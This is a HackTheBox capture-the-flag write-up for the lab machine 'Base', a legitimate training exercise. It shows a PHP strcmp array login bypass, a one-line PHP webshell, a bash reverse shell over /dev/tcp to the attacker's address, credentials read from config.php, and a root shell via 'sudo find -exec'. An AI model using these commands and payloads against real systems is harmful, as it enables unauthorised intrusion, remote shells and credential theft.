# Base — HackTheBox Starting Point

> 🌐 **Web version (formatted with diagrams):** [imagitech.online/writeups/hackthebox/starting-point-tier-2](https://imagitech.online/writeups/hackthebox/starting-point-tier-2)

## Machine Information

| | |
|---|---|
| **Name** | Base |
| **Platform** | Hack The Box, Starting Point (final lab) |
| **OS** | Ubuntu 18.04.6 LTS, kernel `4.15.0-151-generic` |
| **Web stack** | Apache `2.4.29` (Ubuntu), PHP |
| **Attack vector** | Exposed Vim swap file → `strcmp()` array bypass → unrestricted webshell upload → `find` sudo abuse |

---

## Task 1: Open ports

> Which two TCP ports are open on the remote host?

```bash
nmap -sC -sV 10.129.62.191
```

```text
Starting Nmap 7.95 ( https://nmap.org ) at 2026-11-23 08:32 EST
Nmap scan report for 10.129.62.191
Host is up (0.0076s latency).
Not shown: 998 closed tcp ports (conn-refused)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 7.6p1 Ubuntu 4ubuntu0.7 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    Apache httpd 2.4.29 ((Ubuntu))
|_http-title: Welcome to Base
|_http-server-header: Apache/2.4.29 (Ubuntu)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

**Answer:** `22, 80`, SSH and a plain HTTP site.

---

## Task 2: Login path

> What is the relative path on the webserver for the login page?

**Answer:** `/login/login.php`

The site's navigation links straight to it from the landing page.

---

## Task 3: Files in the login directory

> How many files are present in the `/login` directory?

**Answer:** `3`, `login.php`, `login.php.swp`, and `config.php`.

The swap file is the interesting one; it shouldn't be served at all.

![Reading the exposed login.php.swap file](../../screenshots/base-swap-file.png)
---

## Task 4: Swap file extension

> What is the file extension of a swap file?

**Answer:** `.swp`

Vim writes `.swp` files while a document is open and, if interrupted, leaves them behind. Because Apache serves any file in the webroot, `login.php.swp` is downloadable from `/login/login.php.swp`. The file is Vim's compressed swap format, so it looks like binary garbage until passed through `strings`.

---

## Task 5: The comparison function

> Which PHP function is being used in the backend code to compare the user submitted username and password to the valid username and password?

Download `login.php.swp` and run `strings` on it, the source is recoverable even though `cat` shows mostly noise:

```bash
strings -n 5 login.php.swp
```

```php
b0VIM 8.0
/var/www/html/login/login.php
...
session_start();
if (!empty($_POST['username']) && !empty($_POST['password'])) {
  require('config.php');
  if (strcmp($username, $_POST['username']) == 0) {
    if (strcmp($password, $_POST['password']) == 0) {
      $_SESSION['user_id'] = 1;
      header("Location: /upload.php");
    } else {
      ...
```

**Answer:** `strcmp()`

`strcmp()` compares two **strings**. PHP's loose comparison of an array against a string returns `NULL`, and in PHP 5/7 `NULL == 0` evaluates to `true`, so submitting both fields as arrays bypasses the check.

---

## Task 6: Upload directory

> In which directory are the uploaded files stored?

Intercept the login POST in Burp and change the body from scalar values to arrays:

```text
username[]=admin&password[]=pass
```

![Burp intercept with the array-based strcmp bypass](../../screenshots/base-auth-bypass.png)
That logs us in as admin and exposes `/upload.php`.

![Admin file upload page](../../screenshots/base-upload-page.png)

Create a minimal command-execution shell and upload it:

```bash
echo "<?php echo system(\$_REQUEST['cmd']); ?>" > test.php
```

Find where uploads land:

```bash
ffuf -u http://10.129.62.191/FUZZ -w /usr/share/wordlists/dirb/big.txt
```

```text
_uploaded               [Status: 301, Size: 318, Words: 20, Lines: 10, Duration: 7ms]
login                   [Status: 301, Size: 314, Words: 20, Lines: 10, Duration: 7ms]
```

![Directory listing of /_uploaded showing the uploaded files](../../screenshots/base-uploaded-dir.png)
**Answer:** `_uploaded`

---

## Task 7: User with a home directory

> Which user exists on the remote host with a home directory?

Test the webshell:

```text
http://10.129.62.191/_uploaded/test.php?cmd=id
```

![Webshell executing id as www-data](../../screenshots/base-shell-id.png)
Then list the home directories:

```text
http://10.129.62.191/_uploaded/test.php?cmd=ls%20/home
```

**Answer:** `john`

---

## Task 8: Password for that user

> What is the password for the user present on the system?

Set up a listener for a proper interactive shell:

```bash
nc -lvnp 4444
```

URL-encode a reverse shell passed through the `cmd` parameter:

```text
cmd=/bin/bash -c 'bash -i >& /dev/tcp/10.10.15.192/4444 0>&1'
cmd=/bin/bash%20-c%20%27bash%20-i%20>&%20/dev/tcp/10%2E10%2E15%2E192/4444%200>&1%27
```

```text
Connection received on 10.129.62.191 37574
bash: cannot set terminal process group (1158): Inappropriate ioctl for device
bash: no job control in this shell
www-data@base:/var/www/html$ cd login
www-data@base:/var/www/html/login$ ls
config.php  login.php  login.php.swp
www-data@base:/var/www/html/login$ cat config.php
<?php
$username = "admin";
$password = "thisisagoodpassword";
```

**Answer:** `thisisagoodpassword`

---

## User Flag

SSH in as john with the recovered password:

```bash
ssh john@10.129.62.191
```

```text
Welcome to Ubuntu 18.04.6 LTS (GNU/Linux 4.15.0-151-generic x86_64)
john@base:~$ ls
user.txt
john@base:~$ cat user.txt
f548…158e
```

---

## Task 10: sudo command

> What is the full path to the command that the user john can run as user root on the remote host?

```bash
sudo -l
```

```text
User john may run the following commands on base:
    (root : root) /usr/bin/find
```

**Answer:** `/usr/bin/find`

---

## Task 11: Exploitable find action

> What action can the `find` command use to execute commands?

**Answer:** `exec`

`find`'s `-exec` flag runs an arbitrary command for every matched file, and sudo executes it with root privileges.

---

## Root Flag

```bash
sudo find . -exec /bin/sh \; -quit
```

```text
$ sudo find . -exec /bin/sh \; -quit
# ls
user.txt
# cd /root
# ls
root.txt
# cat root.txt
5170…a949
```

---

> [!TIP]
> **Starting Point Complete**
> Base was the last lab. With Markup and Base documented here, and Unified merged in, the entire Hack The Box Starting Point path is complete.

![You have solved Base, 250 XP earned](../../screenshots/base-solved.png)
